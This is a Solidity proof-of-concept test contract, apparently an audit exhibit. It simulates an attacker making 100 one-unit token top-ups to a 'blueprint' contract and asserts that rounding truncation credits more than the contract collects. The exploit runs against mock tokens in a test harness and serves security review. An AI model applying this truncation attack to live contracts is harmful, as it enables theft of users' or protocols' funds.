// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9010_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Admin enables the payment token (real call).
        blueprint.addPaymentAddress(address(mockToken));

        // Attacker funds and approves.
        mockToken.mint(attacker, 1_000);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        for (uint256 i = 0; i < 100; i++) {
            blueprint.userTopUp(address(mockToken), 1);
        }
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(mockToken));
        uint256 collected = mockToken.balanceOf(address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578));

        // Claim: truncation should make credited diverge from collected.
        assertGt(credited, collected, "no truncation divergence");
    }
}
